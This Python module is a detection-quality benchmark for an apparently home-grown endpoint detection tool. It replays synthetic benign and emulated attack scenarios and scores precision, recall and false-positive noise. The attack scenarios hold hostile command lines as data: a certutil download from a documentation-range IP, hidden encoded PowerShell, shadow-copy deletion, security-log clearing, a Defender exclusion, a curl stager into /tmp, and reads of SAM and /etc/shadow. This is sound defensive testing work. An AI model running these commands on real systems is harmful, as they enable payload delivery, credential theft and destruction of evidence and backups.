"""Detection-quality benchmark — the part that decides whether any of this works.

A detection rate without a false-positive rate is marketing. This module makes
both numbers mandatory and reproducible, because the failure mode for a
home-grown EDR is never "it missed the attack" — it is "it produced 400 alerts a
day and the operator turned it off".

What it measures, per rule pack:

  precision                 of the scenarios that alerted, how many were attacks
  recall                    of the attacks, how many alerted
  alerts_per_endpoint_day   the number an operator actually feels
  detection_latency         seconds from the first attack event to the alert
  per-rule FP attribution   *which* rules produce the noise — the actionable part
  tactic coverage           which ATT&CK stages the attacks exercised

How it avoids lying to itself:

  * **Isolated replay.** Every scenario runs in a fresh pipeline. Scenarios
    cannot contaminate each other's baselines, rarity indexes, or thresholds, so
    a result is a property of the rules and not of the run order.
  * **Deterministic.** Given the same corpus and seed, results are identical —
    otherwise "we improved precision" is unfalsifiable.
  * **Train/dev/test separation.** Scenarios are partitioned by a stable hash of
    their name. Tune on train, check on dev, and touch test rarely — otherwise
    the benchmark measures how well the rules memorised the benchmark.
  * **Benign workloads that are genuinely near-miss.** The built-in benign set
    deliberately includes admin scripting, installers writing autostart keys, and
    developer tooling running from temp — the exact activity that looks like an
    attack. A negative corpus made only of easy negatives certifies nothing.

The built-in corpus is synthetic. That is a real limitation and it is stated
here rather than buried: synthetic benign traffic under-represents the long tail
of weird-but-legitimate enterprise software, so the FP numbers this produces are
a floor, not a forecast. Recorded real workloads replace it as they become
available — ``Corpus.from_events`` takes them without any change to the harness.
"""

from __future__ import annotations

import hashlib
import random
from dataclasses import dataclass, field
from typing import Callable, Iterable, Optional

from .rules import severity_rank
from .schema import (
    EV_AUTH, EV_DNS_QUERY, EV_FILE_READ, EV_FILE_RENAME, EV_FILE_WRITE,
    EV_MODULE_LOAD, EV_NET_CONNECT, EV_REGISTRY_SET, EV_SERVICE_INSTALL,
    Event, ProcessRef,
)

LABEL_BENIGN = "benign"
LABEL_MALICIOUS = "malicious"

# One simulated scenario is treated as this much endpoint time when converting
# alert counts into the alerts-per-endpoint-per-day figure. Eight hours = one
# working day of activity for one machine.
SCENARIO_HOURS = 8.0


# ---------------------------------------------------------------------------
# Corpus
# ---------------------------------------------------------------------------

@dataclass
class Scenario:
    """One labelled sequence of events."""
    name:     str
    label:    str                                  # LABEL_BENIGN | LABEL_MALICIOUS
    events:   list = field(default_factory=list)
    technique: str = ""                            # ATT&CK, for malicious
    expect_rules: tuple = ()                       # rules that *should* fire
    notes:    str = ""

    @property
    def start_ts(self) -> float:
        return min((e.ts for e in self.events), default=0.0)

    def split(self, seed: str = "") -> str:
        """Stable train/dev/test assignment.

        Hashing the name (not the index) means adding a scenario never
        reshuffles the existing ones, so a historical result stays comparable.
        """
        h = hashlib.sha256(f"{seed}:{self.name}".encode()).digest()[0]
        if h < 154:      # ~60%
            return "train"
        if h < 205:      # ~20%
            return "dev"
        return "test"    # ~20%


class Corpus:
    """A collection of labelled scenarios."""

    def __init__(self, scenarios: Iterable[Scenario] = ()) -> None:
        self.scenarios = list(scenarios)

    def add(self, s: Scenario) -> None:
        self.scenarios.append(s)

    def subset(self, split: str = "", label: str = "", seed: str = "") -> list:
        out = self.scenarios
        if split:
            out = [s for s in out if s.split(seed) == split]
        if label:
            out = [s for s in out if s.label == label]
        return list(out)

    @classmethod
    def from_events(cls, groups: dict, label: str = LABEL_BENIGN) -> "Corpus":
        """Build a corpus from recorded events: ``{scenario_name: [Event, ...]}``.

        This is the seam for real captured workloads — the synthetic generators
        below exist so the harness is useful before those recordings exist, not
        instead of them.
        """
        return cls(Scenario(name=n, label=label, events=list(evs))
                   for n, evs in groups.items())

    def __len__(self) -> int:
        return len(self.scenarios)


# ---------------------------------------------------------------------------
# Report
# ---------------------------------------------------------------------------

@dataclass
class ScenarioResult:
    name:      str
    label:     str
    split:     str
    alerted:   bool
    severity:  str
    latency:   float                 # seconds from first event to first alert
    rules:     tuple = ()            # rule ids that fired
    chains:    int = 0


@dataclass
class QualityReport:
    """Both numbers, always — plus the attribution needed to act on them."""
    threshold:   str
    true_positives:  int = 0
    false_positives: int = 0
    false_negatives: int = 0
    true_negatives:  int = 0
    results:     list = field(default_factory=list)
    fp_by_rule:  dict = field(default_factory=dict)
    tp_by_rule:  dict = field(default_factory=dict)
    missed:      list = field(default_factory=list)
    benign_scenarios: int = 0
    total_benign_alerts: int = 0

    @property
    def precision(self) -> float:
        d = self.true_positives + self.false_positives
        return self.true_positives / d if d else 0.0

    @property
    def recall(self) -> float:
        d = self.true_positives + self.false_negatives
        return self.true_positives / d if d else 0.0

    @property
    def f1(self) -> float:
        p, r = self.precision, self.recall
        return 2 * p * r / (p + r) if (p + r) else 0.0

    @property
    def alerts_per_endpoint_day(self) -> float:
        """The number that decides whether anyone keeps the product switched on."""
        if not self.benign_scenarios:
            return 0.0
        endpoint_days = self.benign_scenarios * (SCENARIO_HOURS / 24.0)
        return self.total_benign_alerts / endpoint_days if endpoint_days else 0.0

    @property
    def mean_latency(self) -> float:
        lats = [r.latency for r in self.results
                if r.label == LABEL_MALICIOUS and r.alerted]
        return sum(lats) / len(lats) if lats else 0.0

    def noisiest_rules(self, n: int = 5) -> list:
        return sorted(self.fp_by_rule.items(), key=lambda kv: -kv[1])[:n]

    def to_dict(self) -> dict:
        return {
            "threshold": self.threshold,
            "precision": round(self.precision, 4),
            "recall": round(self.recall, 4),
            "f1": round(self.f1, 4),
            "alerts_per_endpoint_day": round(self.alerts_per_endpoint_day, 2),
            "mean_detection_latency_s": round(self.mean_latency, 2),
            "true_positives": self.true_positives,
            "false_positives": self.false_positives,
            "false_negatives": self.false_negatives,
            "true_negatives": self.true_negatives,
            "missed": list(self.missed),
            "noisiest_rules": self.noisiest_rules(),
            "fp_by_rule": dict(self.fp_by_rule),
            "tp_by_rule": dict(self.tp_by_rule),
        }

    def render(self) -> str:
        d = self.to_dict()
        lines = [
            f"detection quality @ severity >= {self.threshold}",
            f"  precision {d['precision']:.3f}   recall {d['recall']:.3f}   "
            f"f1 {d['f1']:.3f}",
            f"  alerts/endpoint/day {d['alerts_per_endpoint_day']:.2f}"
            f"   mean latency {d['mean_detection_latency_s']:.1f}s",
            f"  TP {self.true_positives}  FP {self.false_positives}  "
            f"FN {self.false_negatives}  TN {self.true_negatives}",
        ]
        if self.missed:
            lines.append("  missed: " + ", ".join(self.missed))
        if self.fp_by_rule:
            lines.append("  noisiest: " + ", ".join(
                f"{r}={n}" for r, n in self.noisiest_rules()))
        return "\n".join(lines)


# ---------------------------------------------------------------------------
# Evaluation
# ---------------------------------------------------------------------------

def evaluate(corpus: Corpus, *, rules: Optional[Iterable] = None,
             threshold: str = "medium", split: str = "",
             seed: str = "", pipeline_factory: Optional[Callable] = None
             ) -> QualityReport:
    """Replay a corpus and measure. Deterministic for a given corpus and rules."""
    from .pipeline import NyxPipeline

    def _new():
        if pipeline_factory:
            return pipeline_factory()
        # Fresh rule *instances* per scenario: threshold/sequence/baseline rules
        # carry state, and sharing them across scenarios would leak one
        # scenario's partial matches into the next. This is the single most
        # common way a detection benchmark quietly becomes meaningless.
        from .content import builtin_rules
        return NyxPipeline(rules=list(rules) if rules is not None else builtin_rules(),
                           emit_min_severity="info")

    want = severity_rank(threshold)
    rep = QualityReport(threshold=threshold)

    for sc in corpus.subset(split=split, seed=seed):
        pipe = _new()
        alerted, severity, latency, fired, chains = False, "info", 0.0, set(), 0
        start = sc.start_ts
        for ev in sorted(sc.events, key=lambda e: e.ts):
            pipe.feed(ev)
        for chain in pipe.chains(min_severity="info"):
            chains += 1
            if severity_rank(chain.severity) >= want:
                if not alerted:
                    alerted = True
                    latency = max(0.0, chain.last_ts - start)
                    severity = chain.severity
                for f in chain.findings:
                    fired.add(f.rule_id)

        rep.results.append(ScenarioResult(
            name=sc.name, label=sc.label, split=sc.split(seed), alerted=alerted,
            severity=severity, latency=latency, rules=tuple(sorted(fired)),
            chains=chains))

        if sc.label == LABEL_MALICIOUS:
            if alerted:
                rep.true_positives += 1
                for r in fired:
                    rep.tp_by_rule[r] = rep.tp_by_rule.get(r, 0) + 1
            else:
                rep.false_negatives += 1
                rep.missed.append(sc.name)
        else:
            rep.benign_scenarios += 1
            if alerted:
                rep.false_positives += 1
                rep.total_benign_alerts += sum(
                    1 for c in pipe.chains(min_severity=threshold))
                for r in fired:
                    rep.fp_by_rule[r] = rep.fp_by_rule.get(r, 0) + 1
            else:
                rep.true_negatives += 1
    return rep


# ---------------------------------------------------------------------------
# Synthetic workloads
# ---------------------------------------------------------------------------
#
# These are *near-miss by design*. A negative corpus of obviously-benign events
# proves nothing; these deliberately include the legitimate activity that most
# resembles an attack, so the FP numbers mean something.

def _proc(pid, name, path="", ppid=0, parent="", cmd="", ts=0.0, host="bench",
          signed=True, sha=""):
    from .pipeline import process_event
    return process_event(pid=pid, name=name, path=path, ppid=ppid,
                         parent_name=parent, cmdline=cmd, ts=ts, host=host,
                         signed=signed, sha256=sha)


def _ev(etype, ts, pid, name, target, host="bench", start_ts=0.0):
    return Event(event_type=etype, ts=ts, host=host,
                 actor=ProcessRef(pid=pid, name=name, start_ts=start_ts or ts),
                 target=target, source="bench")


def benign_workloads(seed: int = 7, base_ts: float = 1_700_000_000.0) -> list:
    """Realistic benign scenarios, including the awkward ones."""
    rng = random.Random(seed)
    out = []

    # --- developer workstation: builds from temp, many file writes ---------
    t = base_ts
    evs = [_proc(300, "explorer.exe", "C:/Windows/explorer.exe", ts=t)]
    for i in range(6):
        cpid = 1000 + i
        evs.append(_proc(cpid, "python.exe", "C:/Python/python.exe", ppid=300,
                         parent="explorer.exe", cmd="python build.py", ts=t + i * 30))
        for j in range(12):
            evs.append(_ev(EV_FILE_WRITE, t + i * 30 + j, cpid, "python.exe",
                           {"path": f"C:/proj/build/out{i}_{j}.o"}, start_ts=t + i * 30))
        # Build tooling genuinely runs binaries out of temp.
        evs.append(_proc(2000 + i, "cl.exe", "C:/Users/dev/AppData/Local/Temp/cl.exe",
                         ppid=cpid, parent="python.exe", ts=t + i * 30 + 15))
    for i in range(25):
        evs.append(_ev(EV_DNS_QUERY, t + i * 40, 1000, "python.exe",
                       {"domain": rng.choice(["pypi.org", "files.pythonhosted.org",
                                              "github.com", "registry.npmjs.org"])}))
    out.append(Scenario("benign.developer_build", LABEL_BENIGN, evs,
                        notes="Compilers running from temp; heavy file writes."))

    # --- administrator troubleshooting: the discovery-burst near miss ------
    t = base_ts + 10_000
    evs = [_proc(400, "powershell.exe", "C:/Windows/System32/powershell.exe",
                 ppid=300, parent="explorer.exe",
                 cmd="powershell -NoProfile -File C:/scripts/health.ps1", ts=t)]
    for i, tool in enumerate(["whoami.exe", "hostname.exe", "ipconfig.exe",
                              "systeminfo.exe", "net.exe", "tasklist.exe"]):
        evs.append(_proc(410 + i, tool, f"C:/Windows/System32/{tool}", ppid=400,
                         parent="powershell.exe", ts=t + i * 4))
    out.append(Scenario("benign.admin_troubleshooting", LABEL_BENIGN, evs,
                        notes="An admin running inventory commands — this is the "
                              "activity discovery rules are worst at."))

    # --- software installation: autostart + temp execution ----------------
    t = base_ts + 20_000
    evs = [
        _proc(500, "msiexec.exe", "C:/Windows/System32/msiexec.exe", ppid=300,
              parent="explorer.exe", cmd="msiexec /i C:/Users/dev/Downloads/app.msi", ts=t),
        _proc(510, "setup.exe", "C:/Users/dev/AppData/Local/Temp/setup.exe",
              ppid=500, parent="msiexec.exe", ts=t + 5),
        _ev(EV_FILE_WRITE, t + 8, 510, "setup.exe", {"path": "C:/Program Files/App/app.exe"}),
        _ev(EV_REGISTRY_SET, t + 10, 510, "setup.exe",
            {"key": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
             "value": "C:/Program Files/App/app.exe"}),
        _ev(EV_SERVICE_INSTALL, t + 12, 510, "setup.exe",
            {"name": "AppUpdater", "path": "C:/Program Files/App/upd.exe"}),
        _ev(EV_MODULE_LOAD, t + 14, 510, "setup.exe",
            {"path": "C:/Users/dev/AppData/Local/Temp/vcruntime.dll"}),
    ]
    out.append(Scenario("benign.software_install", LABEL_BENIGN, evs,
                        notes="Installers write autostart keys and run from temp."))

    # --- office work: documents, no shells --------------------------------
    t = base_ts + 30_000
    evs = [_proc(600, "winword.exe", "C:/Office/winword.exe", ppid=300,
                 parent="explorer.exe", ts=t)]
    for i in range(20):
        evs.append(_ev(EV_FILE_WRITE, t + i * 20, 600, "winword.exe",
                       {"path": f"C:/Users/dev/Documents/report{i}.docx"}))
        evs.append(_ev(EV_DNS_QUERY, t + i * 20 + 3, 600, "winword.exe",
                       {"domain": "outlook.office365.com"}))
    out.append(Scenario("benign.office_document_work", LABEL_BENIGN, evs))

    # --- browsing: many domains, many connections -------------------------
    t = base_ts + 40_000
    evs = [_proc(700, "chrome.exe", "C:/Program Files/Chrome/chrome.exe",
                 ppid=300, parent="explorer.exe", ts=t)]
    for i in range(60):
        evs.append(_ev(EV_DNS_QUERY, t + i * 5, 700, "chrome.exe",
                       {"domain": f"cdn{i % 17}.example-site.com"}))
        evs.append(_ev(EV_NET_CONNECT, t + i * 5 + 1, 700, "chrome.exe",
                       {"ip": f"93.184.{i % 255}.10", "port": 443,
                        "bytes_out": rng.randint(500, 5000)}))
    out.append(Scenario("benign.web_browsing", LABEL_BENIGN, evs))

    # --- backup agent: bulk file access, big uploads ----------------------
    t = base_ts + 50_000
    evs = [_proc(800, "backupd.exe", "C:/Program Files/Backup/backupd.exe", ts=t)]
    for i in range(80):
        evs.append(_ev(EV_FILE_READ, t + i * 3, 800, "backupd.exe",
                       {"path": f"C:/Users/dev/Documents/file{i}.dat"}))
    for i in range(30):
        evs.append(_ev(EV_NET_CONNECT, t + i * 10, 800, "backupd.exe",
                       {"ip": "10.0.0.5", "port": 443,
                        "bytes_out": rng.randint(1_000_000, 3_000_000)}))
    out.append(Scenario("benign.backup_agent", LABEL_BENIGN, evs,
                        notes="Bulk reads and large uploads — the exfil near miss."))

    # --- stuck mail client: repeated auth failures ------------------------
    t = base_ts + 60_000
    evs = [_proc(900, "outlook.exe", "C:/Office/outlook.exe", ts=t)]
    for i in range(12):
        evs.append(_ev(EV_AUTH, t + i * 15, 900, "outlook.exe",
                       {"account": "dev@example.com", "result": "failure",
                        "logon_type": "network", "source_ip": "10.0.0.9"}))
    out.append(Scenario("benign.stuck_mail_client", LABEL_BENIGN, evs,
                        notes="One account failing repeatedly — brute force's twin."))

    # --- Linux CI build: the near miss for the whole Unix vocabulary --------
    # This is what a build machine does constantly: a shell running a handful of
    # recon-shaped commands, compilers executing out of /tmp, and curl fetching
    # from package hosts. If the Unix rules cannot tell this from an intrusion
    # they are unusable on the platform the eBPF sensor actually runs on.
    t = base_ts + 70_000
    evs = [_proc(1100, "sh", "/bin/sh", ppid=1, parent="systemd",
                 cmd="/bin/sh -c ./ci/build.sh", ts=t)]
    for i, tool in enumerate(["uname", "id", "hostname"]):
        evs.append(_proc(1110 + i, tool, f"/usr/bin/{tool}", ppid=1100,
                         parent="sh", ts=t + i * 2))
    for i in range(6):
        evs.append(_proc(1200 + i, "cc1", "/tmp/ccache/cc1", ppid=1100,
                         parent="sh", ts=t + 20 + i * 5))
        for j in range(10):
            evs.append(_ev(EV_FILE_WRITE, t + 20 + i * 5 + j * 0.1, 1200 + i,
                           "cc1", {"path": f"/build/out{i}_{j}.o"},
                           start_ts=t + 20 + i * 5))
    for i in range(8):
        evs.append(_proc(1300 + i, "curl", "/usr/bin/curl", ppid=1100, parent="sh",
                         cmd=f"curl -sSL https://registry.example.com/pkg{i}.tgz",
                         ts=t + 80 + i * 3))
    out.append(Scenario("benign.linux_ci_build", LABEL_BENIGN, evs,
                        notes="Shell recon commands, compilers from /tmp, and curl "
                              "fetching packages — all three Unix near misses at once."))

    return out


def attack_scenarios(base_ts: float = 1_700_000_000.0) -> list:
    """Safe emulations of real technique chains. No payloads, only event shapes."""
    out = []

    # --- macro phishing → C2 ---------------------------------------------
    t = base_ts + 100_000
    b64 = "SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAAp"
    evs = [
        _proc(100, "winword.exe", "C:/Office/winword.exe", ppid=300,
              parent="explorer.exe", ts=t),
        _proc(101, "powershell.exe", "C:/Windows/System32/powershell.exe", ppid=100,
              parent="winword.exe",
              cmd=f"powershell -nop -w hidden -enc {b64}", ts=t + 3),
        _ev(EV_FILE_WRITE, t + 6, 101, "powershell.exe",
            {"path": "C:/Users/dev/AppData/Local/Temp/svchost.exe"}, start_ts=t + 3),
        _ev(EV_NET_CONNECT, t + 9, 101, "powershell.exe",
            {"ip": "203.0.113.44", "port": 443}, start_ts=t + 3),
    ]
    out.append(Scenario("attack.macro_phishing_to_c2", LABEL_MALICIOUS, evs,
                        technique="T1566.001 → T1059.001 → T1105",
                        expect_rules=("nyx.exec.office_child_shell",
                                      "nyx.evasion.encoded_script")))

    # --- credential theft → lateral movement ------------------------------
    t = base_ts + 110_000
    evs = [
        _proc(200, "cmd.exe", "C:/Windows/System32/cmd.exe", ppid=300,
              parent="explorer.exe", ts=t),
        _proc(201, "certutil.exe", "C:/Windows/System32/certutil.exe", ppid=200,
              parent="cmd.exe",
              cmd="certutil -urlcache -f http://203.0.113.9/t.exe t.exe", ts=t + 4),
        _ev(EV_FILE_READ, t + 20, 200, "cmd.exe",
            {"path": "C:/Windows/System32/config/SAM"}, start_ts=t),
        _ev(EV_NET_CONNECT, t + 40, 200, "cmd.exe",
            {"ip": "10.0.0.77", "port": 445}, start_ts=t),
    ]
    out.append(Scenario("attack.credential_theft_lateral", LABEL_MALICIOUS, evs,
                        technique="T1105 → T1003 → T1021",
                        expect_rules=("nyx.cred.store_read",
                                      "nyx.lateral.remote_admin_port")))

    # --- ransomware -------------------------------------------------------
    t = base_ts + 120_000
    evs = [
        _proc(400, "locker.exe", "C:/Users/dev/AppData/Local/Temp/locker.exe",
              ppid=300, parent="explorer.exe", ts=t, signed=False, sha="a" * 64),
        _proc(401, "vssadmin.exe", "C:/Windows/System32/vssadmin.exe", ppid=400,
              parent="locker.exe", cmd="vssadmin delete shadows /all /quiet", ts=t + 2),
    ]
    for i in range(70):
        evs.append(_ev(EV_FILE_RENAME, t + 5 + i * 0.5, 400, "locker.exe",
                       {"path": f"C:/Users/dev/Documents/file{i}.docx.locked"},
                       start_ts=t))
    out.append(Scenario("attack.ransomware_encryption", LABEL_MALICIOUS, evs,
                        technique="T1490 → T1486",
                        expect_rules=("nyx.impact.shadow_copy_delete",
                                      "nyx.impact.mass_rename")))

    # --- hands-on-keyboard: discovery then evasion ------------------------
    t = base_ts + 130_000
    evs = [_proc(500, "powershell.exe", "C:/Windows/System32/powershell.exe",
                 ppid=300, parent="explorer.exe",
                 cmd="powershell -nop -w hidden -NonInteractive", ts=t)]
    for i, tool in enumerate(["whoami.exe", "net.exe", "nltest.exe",
                              "dsquery.exe", "quser.exe"]):
        evs.append(_proc(510 + i, tool, f"C:/Windows/System32/{tool}", ppid=500,
                         parent="powershell.exe", ts=t + 2 + i * 3))
    evs.append(_ev(EV_REGISTRY_SET, t + 30, 500, "powershell.exe",
                   {"key": r"HKLM\Software\Microsoft\Windows Defender\Exclusions\Paths",
                    "value": "C:/Users/dev/AppData/Local/Temp"}, start_ts=t))
    evs.append(_proc(520, "wevtutil.exe", "C:/Windows/System32/wevtutil.exe",
                     ppid=500, parent="powershell.exe", cmd="wevtutil cl Security",
                     ts=t + 40))
    out.append(Scenario("attack.hands_on_keyboard", LABEL_MALICIOUS, evs,
                        technique="T1082 → T1562.001 → T1070.001",
                        expect_rules=("nyx.discovery.tool_burst",
                                      "nyx.evasion.av_exclusion",
                                      "nyx.evasion.event_log_cleared")))

    # --- masquerading implant with persistence ----------------------------
    t = base_ts + 140_000
    evs = [
        _proc(600, "svchost.exe", "C:/Users/dev/AppData/Roaming/svchost.exe",
              ppid=300, parent="explorer.exe", ts=t, signed=False, sha="b" * 64),
        _ev(EV_REGISTRY_SET, t + 5, 600, "svchost.exe",
            {"key": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
             "value": "C:/Users/dev/AppData/Roaming/svchost.exe"}, start_ts=t),
        _ev(EV_SERVICE_INSTALL, t + 8, 600, "svchost.exe",
            {"name": "WinUpdate", "path": "C:/Users/dev/AppData/Local/Temp/u.exe"},
            start_ts=t),
    ]
    for i in range(24):
        evs.append(_ev(EV_NET_CONNECT, t + 30 + i * 25, 600, "svchost.exe",
                       {"ip": "198.51.100.7", "port": 8443, "bytes_out": 800},
                       start_ts=t))
    out.append(Scenario("attack.masquerade_persist_beacon", LABEL_MALICIOUS, evs,
                        technique="T1036.005 → T1547.001 → T1071",
                        expect_rules=("nyx.evasion.masquerade_system_name",
                                      "nyx.persist.run_key")))

    # --- Linux intrusion: recon, stager from /tmp, bare-IP fetch, cred read --
    # Deliberately shaped like the benign CI scenario above (a shell running
    # ordinary utilities) and separated from it only by behaviour: more distinct
    # recon tools, a system binary name in the wrong place, a fetch from a raw
    # IP, and a read of credential material.
    t = base_ts + 150_000
    evs = [_proc(2100, "sh", "/bin/sh", ppid=1, parent="sshd",
                 cmd="/bin/sh -i", ts=t)]
    for i, tool in enumerate(["whoami", "id", "hostname", "uname", "w", "getent"]):
        evs.append(_proc(2110 + i, tool, f"/usr/bin/{tool}", ppid=2100,
                         parent="sh", ts=t + 2 + i * 3))
    evs += [
        _proc(2200, "curl", "/usr/bin/curl", ppid=2100, parent="sh",
              cmd="curl -s http://198.51.100.23/s -o /tmp/systemd", ts=t + 30),
        _proc(2201, "systemd", "/tmp/systemd", ppid=2100, parent="sh",
              ts=t + 35, signed=False),
        _ev(EV_FILE_READ, t + 40, 2201, "systemd", {"path": "/etc/shadow"},
            start_ts=t + 35),
        _ev(EV_NET_CONNECT, t + 50, 2201, "systemd",
            {"ip": "198.51.100.23", "port": 8443}, start_ts=t + 35),
    ]
    out.append(Scenario("attack.linux_recon_stager", LABEL_MALICIOUS, evs,
                        technique="T1082 → T1105 → T1036.005 → T1003",
                        expect_rules=("nyx.discovery.tool_burst",
                                      "nyx.c2.lolbin_download",
                                      "nyx.evasion.system_name_wrong_path",
                                      "nyx.cred.store_read")))

    return out


def default_corpus(seed: int = 7) -> Corpus:
    """The shipped benchmark: near-miss benign workloads plus emulated attacks."""
    return Corpus(benign_workloads(seed) + attack_scenarios())


__all__ = [
    "Corpus", "LABEL_BENIGN", "LABEL_MALICIOUS", "QualityReport", "Scenario",
    "ScenarioResult", "attack_scenarios", "benign_workloads", "default_corpus",
    "evaluate",
]
